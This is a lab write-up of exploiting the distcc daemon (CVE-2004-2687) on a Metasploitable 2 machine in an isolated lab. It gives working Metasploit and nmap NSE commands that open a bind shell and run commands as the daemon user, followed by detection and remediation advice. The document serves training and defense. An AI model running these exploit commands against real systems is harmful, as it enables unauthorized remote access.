# Write-up 03 — distcc Daemon Command Execution (CVE-2004-2687)

| | |
|---|---|
| **Target** | VULN01 (Metasploitable 2), `10.10.30.10`, LAN_VULN |
| **Attacker** | KALI01, `10.10.20.10`, LAN_ATTACK |
| **Service** | distccd (distributed C compiler daemon) on TCP/3632 |
| **Vulnerability** | Unauthenticated command execution via a weak distccd configuration (CVE-2004-2687) |
| **Impact** | Remote command execution as the `daemon` user (not root) |
| **Result** | Command execution as `uid=1(daemon)` on VULN01 via two independent methods |

> Lab note: everything runs on isolated VirtualBox internal networks on a single host.
> LAN_VULN has no internet access and no route out except through FW01.

## 1. Target

Remote command execution on the distcc service of VULN01, comparing an automated
(Metasploit) and a tool-based (nmap NSE) technique, and noting that — unlike vsftpd and
Samba — this foothold is **not root**.

## 2. Reconnaissance

From the earlier nmap scan (see `recon-services.txt`):

```
3632/tcp open  distccd  distccd v1 ((GNU) 4.2.4 (Ubuntu 4.2.4-1ubuntu4))
```

An open **distccd** on port 3632 is unusual to expose and immediately worth testing.

## 3. The vulnerability

**distcc** distributes C/C++ compile jobs across several machines to speed up large
builds. The worker daemon, `distccd`, listens on TCP/3632 and runs compile commands it
receives.

The problem is a **weak configuration**, not a code bug: when distccd is started without
restricting who may connect (no `--allow` list and bound to all interfaces), it accepts
jobs from **anyone on the network** with no authentication. An attacker can send a crafted
job that makes the daemon run an **arbitrary shell command** instead of a compiler.

Crucially, distccd runs as the unprivileged **`daemon`** user, so this gives a foothold as
`daemon`, not root — a realistic "initial access" that would then need **privilege
escalation** to reach root.

## 4. Exploitation

### Method A — Metasploit (bind shell)

The lab firewall again blocks reverse shells from LAN_VULN, so a **bind** payload is used.

```
msf > use exploit/unix/misc/distcc_exec
msf exploit(unix/misc/distcc_exec) > set RHOSTS 10.10.30.10
msf exploit(unix/misc/distcc_exec) > set PAYLOAD cmd/unix/bind_perl
msf exploit(unix/misc/distcc_exec) > run
[*] Started bind TCP handler against 10.10.30.10:4444
[*] Command shell session 3 opened (10.10.20.10:46101 -> 10.10.30.10:4444)

id
uid=1(daemon) gid=1(daemon) groups=1(daemon)
hostname
metasploitable
```

![Metasploit distcc_exec with a bind_perl payload opens a shell on VULN01; id returns uid=1(daemon), not root](../screenshots/phase4-distcc-msf-bind.webp)

The resulting shell is `uid=1(daemon)` — confirming this is a low-privilege foothold.

### Method B — nmap NSE script

nmap's scripting engine ships a module that speaks the distcc protocol and runs a command
on the target, printing its output — a single-command proof that does not need Metasploit.

```
$ nmap -p 3632 10.10.30.10 --script distcc-cve2004-2687 \
       --script-args="distcc-cve2004-2687.cmd='id'"

PORT     STATE SERVICE
3632/tcp open  distccd
| distcc-cve2004-2687:
|   VULNERABLE:
|   distcc Daemon Command Execution
|     State: VULNERABLE (Exploitable)
|     IDs:  CVE:CVE-2004-2687
|     Risk factor: High  CVSSv2: 9.3 (HIGH) (AV:N/AC:M/Au:N/C:C/I:C/A:C)
|       Allows executing of arbitrary commands on systems running distccd 3.1 and
|       earlier. The vulnerability is the consequence of weak service configuration.
|     Disclosure date: 2002-02-01
|     Extra information:
|       uid=1(daemon) gid=1(daemon) groups=1(daemon)
```

![nmap distcc-cve2004-2687 script reports the target VULNERABLE (Exploitable), CVSSv2 9.3, and runs id returning uid=1(daemon)](../screenshots/phase4-distcc-nmap-nse.webp)

The `Extra information` block shows the output of the injected `id` command —
`uid=1(daemon)` — the same result as Metasploit, proven with a different tool.

## 5. Observations worth keeping

- **Not every exploit gives root.** vsftpd and Samba landed a root shell directly; distcc
  lands only `daemon`. A real engagement would continue with **local privilege escalation**
  (e.g. a vulnerable local service or kernel exploit on this old host) to go from `daemon`
  to root. This exploit is the *initial foothold*, not the end.
- **Firewall still decides bind vs reverse.** As with the previous two targets, the default
  reverse payload is blocked by LAN_VULN egress rules; a bind payload is required.
- **Two tools, same result.** nmap NSE is fast and self-contained (great for verification);
  Metasploit gives an interactive shell for further work. Using both shows command of the
  tooling.

## 6. Detection (blue team)

- An exposed distccd on 3632 reachable from untrusted networks is itself a finding.
- distccd running compile "jobs" that are actually shell commands; unexpected child
  processes of `distccd` (a shell, `nc`, `perl`).
- On a sensitive segment, firewall logs of blocked outbound connections from the host (the
  reverse-shell callback FW01 drops).

## 7. Root cause and remediation

- **Root cause:** distccd exposed to the network with no access control (weak
  configuration), allowing anyone to submit jobs that run commands as `daemon`.
- **Remediation:**
  - Do not expose distccd to untrusted networks; bind it to localhost or a trusted build
    subnet only.
  - Start distccd with an explicit `--allow` list of permitted client addresses.
  - Remove distcc entirely where it is not needed.
  - Keep egress filtering on sensitive segments (already in place here).

## 8. Summary

Unauthenticated remote command execution was achieved on VULN01's distcc service, both
with Metasploit (an interactive bind shell) and with nmap's NSE script. Unlike the earlier
targets, the access gained is the unprivileged `daemon` user — a realistic initial foothold
that would require privilege escalation to become root, and a good illustration that
exploitation and full compromise are not always the same step.
